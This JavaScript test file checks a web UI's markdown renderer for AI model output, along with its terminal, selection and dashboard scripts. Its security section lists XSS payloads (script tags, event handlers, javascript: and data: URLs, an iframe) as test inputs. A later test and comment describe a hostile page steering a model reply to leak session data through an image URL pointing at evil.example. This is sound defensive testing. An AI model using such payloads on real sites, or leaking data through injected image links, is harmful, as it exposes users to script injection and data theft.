// Golden corpus for the markdown renderer (internal/webui/static/markdown.js).
// The renderer is security-relevant surface (it renders model output) and
// has regressed before (inline code swallowing newlines into "pills"), so
// these properties are pinned: no script/style/event-handler injection, no
// javascript: URLs, inline <code> never crosses a line, fences become the
// codeblock widget, tables parse, streaming prefixes stay sane.
// Run: node md_test.mjs   (or make md-test)
import { createRequire } from 'module';
import { fileURLToPath } from 'url';
import { dirname, join } from 'path';
import { readFileSync } from 'fs';

const require = createRequire(import.meta.url);
const here = dirname(fileURLToPath(import.meta.url));
const hlmod = require(join(here, '../static/vendor/highlight.min.js'));
globalThis.hljs = hlmod.default || hlmod;
const mdi = require(join(here, '../static/vendor/markdown-it.min.js'));
globalThis.markdownit = mdi.default || mdi;

const { render, renderOutput, codeBlocks } = require(join(here, '../static/markdown.js'));
const fmt = require(join(here, '../static/format.js'));

let pass = 0, fail = 0;
const bad = [];
function check(name, cond, extra = '') {
  if (cond) { pass++; }
  else { fail++; bad.push(`${name}${extra ? ' — ' + extra : ''}`); }
}

// --- numbers read as the terminal prints them (Go's table) ----------------
const table = JSON.parse(readFileSync(join(here, '../../textfmt/testdata/format.json'), 'utf8'));
for (const [ms, want] of table.duration_ms) check(`duration ${ms}ms`, fmt.durationExact(ms) === want, `got ${fmt.durationExact(ms)} want ${want}`);
for (const [n, want] of table.tokens) check(`tokens ${n}`, fmt.tokensExact(n) === want, `got ${fmt.tokensExact(n)} want ${want}`);

// --- security: nothing executable may survive -----------------------------
const hostile = [
  '<script>alert(1)</script>',
  '<img src=x onerror=alert(1)>',
  '<svg onload=alert(1)>',
  '<a href="javascript:alert(1)">x</a>',
  '[click](javascript:alert(1))',
  '[click](data:text/html;base64,PHNjcmlwdD4=)',
  '<iframe src="https://evil"></iframe>',
  '"><script>alert(1)</script>',
  '<?php echo 1; ?>',
];
for (const [i, src] of hostile.entries()) {
  const out = render(src, true);
  check(`hostile ${i} has no <script`, !out.includes('<script'));
  check(`hostile ${i} no raw <img>/<svg> tag`, !out.includes('<img') && !out.includes('<svg'));
  check(`hostile ${i} no executable href`, !/href="(javascript:|data:text\/html|vbscript:)/.test(out));
  check(`hostile ${i} has no <iframe`, !out.includes('<iframe'));
}

// --- a markdown image in model output is not fetched by itself -------------
// An <img> loads the moment it is drawn: a reply steered by a hostile page
// could put what the session read into the URL of an image, and the
// browser would send it off with no click. The image becomes a link.
for (const fin of [false, true]) {
  const out = render('look: ![chart](https://evil.example/c.png?d=SECRET)', fin);
  check(`image is not drawn as <img> (final=${fin})`, !out.includes('<img'), out);
  check(`image stays reachable as a link (final=${fin})`, out.includes('href="https://evil.example/c.png?d=SECRET"') && out.includes('chart'), out);
}
check('image with a javascript: src is not a link', !/href="javascript:/i.test(render('![x](javascript:alert(1))', true)));

// --- the pill regression: inline code never crosses a line ----------------
const pillCase = '` lone\nnext line of prose\n` another\n`third';
for (const fin of [false, true]) {
  const out = render(pillCase, fin);
  for (const m of out.matchAll(/<code>([\s\S]*?)<\/code>/g)) {
    check(`inline code single-line (final=${fin})`, !m[1].includes('\n'), JSON.stringify(m[1].slice(0, 40)));
  }
}
// the recorded-session shape: fence fragment + heavy inline code
const session = [
  'The `INI.Parser` resolves `%(key)s` references.',
  '',
  '```python',
  'def f(self):\n    return self._raw_get("s", "k")',
  '```',
  '',
  'then `seen` and `ParseError` plus `a=%(b)s / b=%(a)s`',
  '` stray at a line start',
  'normal prose after',
].join('\n');
{
  const out = render(session, true);
  check('session: two fenced codeblocks', (out.match(/class="codeblock"/g) || []).length === 1);
  check('session: python highlighted', out.includes('hljs-') || out.includes('tk'), out.slice(0, 200));
  for (const m of out.matchAll(/<code>([\s\S]*?)<\/code>/g)) {
    check('session: inline code single-line', !m[1].includes('\n'), JSON.stringify(m[1].slice(0, 40)));
  }
  check('session: stray backtick stays literal', out.includes('` stray at a line start'));
}

// --- fences ----------------------------------------------------------------
{
  const out = render('```go\nfunc main() {}\n```', true);
  check('fence becomes codeblock widget', out.includes('class="codeblock"'));
  check('fence keeps language', out.includes('data-lang="go"'));
  check('fence hljs on final', out.includes('hljs-keyword'));
  const streaming = render('```go\nreturn fmt.Println("hi")', false);
  check('unclosed fence streams as codeblock', streaming.includes('class="codeblock"'));
  check('streaming fence uses generic tokenizer', streaming.includes('ts') && !streaming.includes('hljs-'));
  // A longer fence holds a shorter one: the inner ```js line neither
  // closes it nor lets the blank-line splitter cut the example apart.
  const nested = render('````markdown\nExample:\n\n```js\nlet x = 1\n```\n\nafter\n````\n\n# Title', true);
  check('nested fence stays one codeblock', (nested.match(/class="codeblock"/g) || []).length === 1, nested.slice(0, 300));
  check('nested fence body kept inside', !nested.includes('<p>let x') && !nested.includes('<p>after'));
  check('heading after nested fence', nested.includes('<h1>Title</h1>'));
  const infoLine = render('```\na\n\n```go\nb\n```', true);
  check('fence line with info string does not close', (infoLine.match(/class="codeblock"/g) || []).length === 1, infoLine.slice(0, 300));
  const mm = render('```mermaid\ngraph TD; A-->B\n```', true);
  check('mermaid fence marked for drawing', mm.includes('data-lang="mermaid"'));
}

// --- block basics ------------------------------------------------------------
check('heading', render('# Title', true).includes('<h1>Title</h1>'));
check('table', render('| a | b |\n|---|---|\n| 1 | 2 |', true).includes('<table>'));
check('list', render('- one\n- two', true).includes('<li>'));
check('bold', render('**x**', true).includes('<strong>'));
check('inline code', render('a `b` c', true).includes('<code>b</code>'));
check('link gets target blank', render('[a](https://x.com)', true).includes('target="_blank"'));
check('empty', render('', true) === '');
check('escape amp', render('a & b', true).includes('a &amp; b'));

// --- tool output highlighting -------------------------------------------------
{
  const out = renderOutput('read_file', 'internal/x/parser.go', 'package main\nfunc main() {}');
  check('tool output go -> hljs', out.includes('hljs-keyword'));
  const plain = renderOutput('bash', 'go build', 'total 12\n# clean');
  check('bash comment highlighted', plain.includes('tc') || plain.includes('hljs-comment'));
  const huge = 'x'.repeat(300_000);
  check('huge output stays plain', renderOutput('read_file', 'a.go', huge) === huge);
  const noLang = renderOutput('list_dir', '/tmp', 'a\nb');
  check('no-language output escaped', noLang.includes('a\nb'));
}

// --- streaming a long code block does not keep every prefix of it ---------
{
  const before = codeBlocks.size;
  let src = 'intro\n\n```go\n', out = '';
  for (let i = 0; i < 500; i++) { src += `x := ${i}\n`; out = render(src, false); }
  const grown = codeBlocks.size - before;
  check('streamed block keeps one copy source, not one per chunk', grown <= 2, `${grown} entries`);
  const bid = (/data-bid="([^"]+)"/.exec(out) || [])[1];
  check('streaming block copy source is the latest', codeBlocks.get(bid) === src.slice(src.indexOf('```go\n') + 6).replace(/\n$/, ''));
  const fin = render(src + '```', true);
  const fbid = (/data-bid="([^"]+)"/.exec(fin) || [])[1];
  check('finished block copy source kept', (codeBlocks.get(fbid) || '').endsWith('x := 499'));
}

// --- streaming sanity: prefixes of one document stay well-formed -------------
{
  const doc = 'intro paragraph\n\n```py\nx = 1\n```\n\n| a |\n|---|\n| 1 |\n\n- item\n\ntail `code` here';
  let prev = '';
  for (let n = 10; n < doc.length; n += 17) {
    const out = render(doc.slice(0, n), false);
    check(`prefix ${n}: no <script`, !out.includes('<script'));
    const opens = (out.match(/<p>/g) || []).length, closes = (out.match(/<\/p>/g) || []).length;
    check(`prefix ${n}: balanced <p>`, opens === closes, `${opens} vs ${closes}`);
    prev = out;
  }
  check('full doc final differs from last prefix (final highlighting)', render(doc, true) !== prev);
}

// --- terminal tab: one socket per terminal, however fast the tab flips -----
// Leaving the Terminal tab and coming back while its socket was still
// opening started a second one; the first one's open handler then bound
// keystrokes to the new terminal too, so every key reached the shell twice
// and the first shell never closed.
{
  const vm = require('vm');
  const sockets = [], terms = [];
  class FakeWS {
    constructor(url) { this.url = url; this.readyState = 0; this.sent = []; sockets.push(this); }
    send(d) { this.sent.push(d); }
    close() { if (this.readyState !== 3) { this.readyState = 3; if (this.onclose) this.onclose(); } }
  }
  Object.assign(FakeWS, { CONNECTING: 0, OPEN: 1, CLOSING: 2, CLOSED: 3 });
  class FakeTerm {
    constructor() { this.options = {}; this.rows = 24; this.cols = 80; this.data = []; this.out = ''; terms.push(this); }
    loadAddon() {} open() {} focus() {} dispose() { this.disposed = true; }
    onSelectionChange() {} attachCustomKeyEventHandler(fn) { this.keys = fn; }
    hasSelection() { return !!this.selected; } getSelection() { return this.selected; } clearSelection() { this.selected = ''; }
    onData(fn) { this.data.push(fn); }
    write(s) { this.out += s; }
  }
  const win = {
    WebSocket: FakeWS, Terminal: FakeTerm, JanetPath: (p) => p,
    FitAddon: { FitAddon: class { fit() {} } },
    ResizeObserver: class { observe() {} },
    requestAnimationFrame: () => {},
    location: { protocol: 'http:', host: 'x' },
    document: { documentElement: { dataset: {} }, fonts: { ready: new Promise(() => {}) }, createElement: () => ({ addEventListener() {} }) },
  };
  win.window = win;
  vm.runInNewContext(readFileSync(join(here, '../static/terminal.js'), 'utf8'), win);
  const added = [];
  const tt = win.JanetTerminal({ hidden: true, clientHeight: 400, appendChild() {} }, '', { add: (t) => added.push(t), announce() {} });
  tt.show(); tt.hide(); tt.show();
  for (const ws of sockets) if (ws.readyState === 0) { ws.readyState = 1; ws.onopen(); }
  for (const fn of terms[terms.length - 1].data) fn('a');
  const ins = sockets.flatMap((ws) => ws.sent).filter((d) => JSON.parse(d).type === 'in');
  check('terminal: a key reaches the shell once', ins.length === 1, `sent ${ins.length} times`);
  const live = sockets.filter((ws) => ws.readyState !== 3).length;
  check('terminal: one live socket', live === 1, `${live} live of ${sockets.length}`);
  // Alt+A takes the selection, and is the shell's when there is none.
  const t0 = terms[terms.length - 1];
  const altA = () => t0.keys({ type: 'keydown', altKey: true, code: 'KeyA', preventDefault() {} });
  check('terminal: Alt+A with nothing selected goes to the shell', altA() === true && !added.length);
  t0.selected = 'out';
  check('terminal: Alt+A adds the selection', altA() === false && added.join() === 'out' && !t0.selected, added.join());
  // A dead shell's socket is replaced, and the old one's late events land nowhere.
  const old = sockets[sockets.length - 1];
  old.close();
  tt.show();
  const fresh = sockets[sockets.length - 1];
  check('terminal: a closed socket is replaced', fresh !== old);
  fresh.readyState = 1; fresh.onopen();
  old.onmessage({ data: JSON.stringify({ type: 'out', data: 'STALE' }) });
  check('terminal: a stale socket writes nothing', !terms[terms.length - 1].out.includes('STALE'));
  // An observer page names itself, or the socket would go out under the
  // browser's cookie, which may be the controller's. The line a closed
  // terminal ends on says why there is no shell.
  const obs = win.JanetTerminal({ hidden: true, clientHeight: 400, appendChild() {} }, '?client=obs-1');
  obs.show();
  const refused = sockets[sockets.length - 1];
  check('terminal: an observer names its client', refused.url.endsWith('/api/term?client=obs-1'), refused.url);
  refused.close();
  check('terminal: a refused socket says control is missing', terms[terms.length - 1].out.includes('does not control the session'), terms[terms.length - 1].out);
  obs.show();
  const taken = sockets[sockets.length - 1];
  taken.readyState = 1; taken.onopen();
  taken.onclose({ reason: 'this session is controlled by the phone' });
  check('terminal: the reason for a hang-up is shown', terms[terms.length - 1].out.includes('controlled by the phone'), terms[terms.length - 1].out);
}

// --- what a selection adds to the prompt -----------------------------------
{
  const vm = require('vm');
  const win = {};
  win.window = win;
  vm.runInNewContext(readFileSync(join(here, '../static/selection.js'), 'utf8'), win);
  const S = win.JanetSelection;
  const fenced = S.fenced('bash: x', '', 'a ```` b').block;
  check('selection: the fence is longer than any inside', fenced === 'bash: x\n`````\na ```` b\n`````', fenced);
  const term = S.terminal('one   \r\n\u001b two\t \n\n').block;
  check('selection: terminal text has no padding or control characters', term === 'Terminal\n```\none\n two\n```', JSON.stringify(term));
  check('selection: an empty terminal selection adds nothing', S.terminal('   \n ') === null);
}

// The dashboard: a reply typed for one prompt is never sent as the answer
// to the one that took its place.
{
  const el = () => ({ hidden: false, innerHTML: '', textContent: '', h: {}, addEventListener(t, f) { this.h[t] = f; }, querySelector() { return null; }, setAttribute() {}, focus() {} });
  const els = {};
  const posted = [];
  let prompt = 'P1';
  let tick = null;
  const rows = () => ['s1', 's2'].map((id) => ({ id, title: id, kind: 'bg', canReply: true, waiting: 'q', pending: { text: 'q' }, prompt: id === 's1' ? prompt : 'other', updated: '' }));
  const document = { activeElement: null, getElementById: (id) => (els[id] = els[id] || el()) };
  const win = {
    document, window: { dispatchEvent() {} }, Event: class {}, setInterval: (f) => { tick = f; }, clearInterval() {},
    fetch: async (u, o) => {
      if (!o) return { ok: true, json: async () => ({ groups: { awaiting: rows() } }) };
      posted.push(JSON.parse(o.body));
      const ok = posted[posted.length - 1].for === prompt;
      return { ok, text: async () => (ok ? '{}' : 'that prompt is no longer the one waiting') };
    },
  };
  require('vm').runInNewContext(readFileSync(join(here, '../static/dashboard.js'), 'utf8'), win);
  const settle = () => new Promise((r) => setTimeout(r, 5));
  const forms = () => [...els['dash-body'].innerHTML.matchAll(/data-id="(s\d)" data-for="([^"]*)".*? value="([^"]*)"/g)].map((m) => m.slice(1).join('|')).join(' ');
  win.window.janetDashboard.open(); await settle();
  const form = { dataset: { id: 's1', for: 'P1' }, querySelector: () => ({ value: 'no, keep it' }) };
  document.activeElement = { value: 'no, keep it', closest: () => form, blur() { document.activeElement = null; } };
  tick(); await settle();
  document.activeElement = null; prompt = 'P2';
  tick(); await settle();
  check('dashboard: a draft keeps the prompt and the card it was typed for', forms() === 's1|P1|no, keep it s2|other|', forms());
  const submit = () => els['dash-body'].h.submit({ target: { closest: () => form }, preventDefault() {} });
  document.activeElement = { closest: () => form, blur() { document.activeElement = null; } };
  await submit(); await settle();
  check('dashboard: it is refused, and the box then answers the new prompt', posted[0].for === 'P1' && forms() === 's1|P2|no, keep it s2|other|', forms());
}

console.log(`md-test: ${pass} pass, ${fail} fail`);
if (bad.length) { console.log('FAILURES:'); for (const b of bad) console.log(' -', b); }
process.exit(fail ? 1 : 0);
